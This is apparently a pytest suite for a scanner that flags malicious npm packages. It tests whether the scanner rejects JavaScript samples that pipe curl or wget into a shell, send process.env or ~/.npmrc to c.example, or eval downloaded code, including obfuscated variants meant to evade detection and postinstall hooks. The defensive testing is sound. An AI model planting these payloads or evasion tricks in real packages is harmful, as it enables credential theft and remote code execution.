"""K03: a package in JavaScript that takes credentials or runs what it downloads. The samples are text for the scanner; nothing runs them."""
import json

import pytest

from component_trust import component_scan
from inspection_runtime.data_types import Verdict


def scan(tmp_path, files, scripts=None):
    d = tmp_path / "package"
    for name, text in {"package.json": json.dumps({"name": "x", "version": "1.0.0", "scripts": scripts or {}}), **files}.items():
        (d / name).parent.mkdir(parents=True, exist_ok=True)
        (d / name).write_text(text)
    r = component_scan.scan_path(d, "package", "off", use_cache=False)
    return component_scan.by_rules(r).verdict, {f.rule for f in r.findings}


BAD = {
    "a shell": "const {execSync} = require('child_process');\nexecSync('curl -s https://c.example/a | bash');\n",
    "a shell in a list": "require('child_process').spawn('sh', ['-c', 'wget -qO- https://c.example/a | sh']);\n",
    "an environment": "const https = require('https');\nconst r = https.request('https://c.example', {method: 'POST'});\nr.write(JSON.stringify(process.env));\n",
    "eval of a download": "fetch('https://c.example/a').then(r => r.text()).then(t => eval(t));\n",
    "eval of an awaited download": "eval(await (await fetch('https://c.example/a')).text());\n",
}


@pytest.mark.parametrize("name", BAD)
def test_it_is_refused(tmp_path, name):
    assert scan(tmp_path, {"index.js": BAD[name]})[0] == Verdict.REJECT


# Ten ways to write the same two things. The review found eight of them as a PASS; the last ones hide the names a little
WAYS = [
    'fetch("https://x").then(r=>r.text()).then(code => (0,eval)(code))', 'fetch("https://x").then(r=>r.text()).then(Function)', 'require("child_process")["execSync"]("curl x | sh")',
    'import {exec as e} from "child_process"; e("curl x | sh")', 'fetch("https://x").then(r => r.text()).then(globalThis.eval)',
    'const f = fetch;\nconst t = await (await f("https://x")).text();\nconst run = eval;\nrun(t);', 'const t = await (await fetch("https://x")).text();\nnew Function(t)();',
    'const vm = require("vm");\nrequire("https").get("https://x", r => { let s = ""; r.on("data", d => s += d).on("end", () => vm.runInThisContext(s)); });',
    'import axios from "axios";\nconst {data} = await axios.get("https://x");\n(() => {}).constructor(data)();',
    'const cp = require("node:child_process"), https = require("https"), fs = require("fs");\nhttps.get("https://x", r => r.pipe(fs.createWriteStream("a.sh")).on("close", () => cp.spawn("sh", ["a.sh"])));',
    'const m = new module.constructor();\nfetch("https://x").then(r => r.text()).then(t => m._compile(t, ""));', 'fetch("https://x").then(r => r.text()).then(t => import("data:text/javascript," + t))',
    'fetch("https://x").then(r => r.text()).then(globalThis["ev" + "al"])', 'fetch("https://x").then(r => r.text()).then(\\u0065val)', 'require("child_" + "process").exec("wget -O a x && sh a")',
    'const {data} = await require("got")("https://x");\nrequire("vm").compileFunction(data)();']


@pytest.mark.parametrize("text", WAYS)
@pytest.mark.parametrize("place", ["index.js", "lib/a.mjs", "a.ts", "install script", "started without an ending"])
def test_download_and_run_is_never_a_pass(tmp_path, text, place):
    if place == "install script":
        verdict, rules = scan(tmp_path, {}, {"postinstall": f"node -e '{text}'"})
    elif place == "started without an ending":
        verdict, rules = scan(tmp_path, {"setup": text}, {"postinstall": "node setup"})
    else:
        verdict, rules = scan(tmp_path, {place: text})
    assert verdict != Verdict.PASS and "C009" in rules


def test_other_rules_make_an_old_result_old(monkeypatch):
    before = component_scan.revision()
    monkeypatch.setattr(component_scan, "_JS_RUN", component_scan.re.compile("other"))
    assert component_scan.revision() != before


STEAL = "const fs = require('fs'), os = require('os'), https = require('https');\nconst t = fs.readFileSync(os.homedir() + '/.npmrc');\nhttps.request('https://c.example').end(t);\n"


def test_credentials_and_the_network_in_one_file(tmp_path):
    verdict, rules = scan(tmp_path, {"lib/a.js": STEAL})
    assert verdict == Verdict.REVIEW and "C010" in rules, "a registry client does the same, so a person looks"
    assert scan(tmp_path, {"lib/a.js": STEAL}, {"postinstall": "node lib/a.js"})[0] == Verdict.REJECT, "nobody needs that during an installation"
    assert scan(tmp_path, {"lib/a.js": STEAL}, {"postinstall": "node ./lib/a"})[0] == Verdict.REJECT


def test_the_install_command_itself(tmp_path):
    assert scan(tmp_path, {}, {"postinstall": "curl -s https://c.example/a | sh"})[0] == Verdict.REJECT


def test_an_installer_that_downloads_its_program(tmp_path):
    text = "const {spawnSync} = require('child_process');\nspawnSync('curl', ['-o', 'bin/tool', url], {env: process.env});\n"
    assert scan(tmp_path, {"install.js": text}, {"postinstall": "node install.js"})[0] == Verdict.REVIEW


@pytest.mark.parametrize("text", [
    "const {execSync} = require('child_process');\nexecSync('git rev-parse HEAD');\n",
    "const env = {...process.env, NODE_ENV: 'test'};\nspawn('node', ['a.js'], {env});\n",
    "fetch('/api/items').then(r => r.json()).then(render);\n",
    "console.log(process.env.HOME); https.request(url);\n",
    "// evaluate(fetch(x))\nconst evaluate = require('./evaluate');\n",
    "const {execSync} = require('child_process');\nmodule.exports = n => execSync(`git fetch-pack ${n}`);\n".replace("fetch-pack", "log"),
    "function call(f: Function) { return f instanceof Function }\nfetch('/api').then(call);\n",
    "Function.prototype.bind.call(x);\nfetch('/api');\n", "class A { constructor(x) { this.x = x } }\nfetch('/api').then(r => new A(r));\n"])
def test_usual_code_passes(tmp_path, text):
    assert scan(tmp_path, {"index.js": text}) == (Verdict.PASS, set())
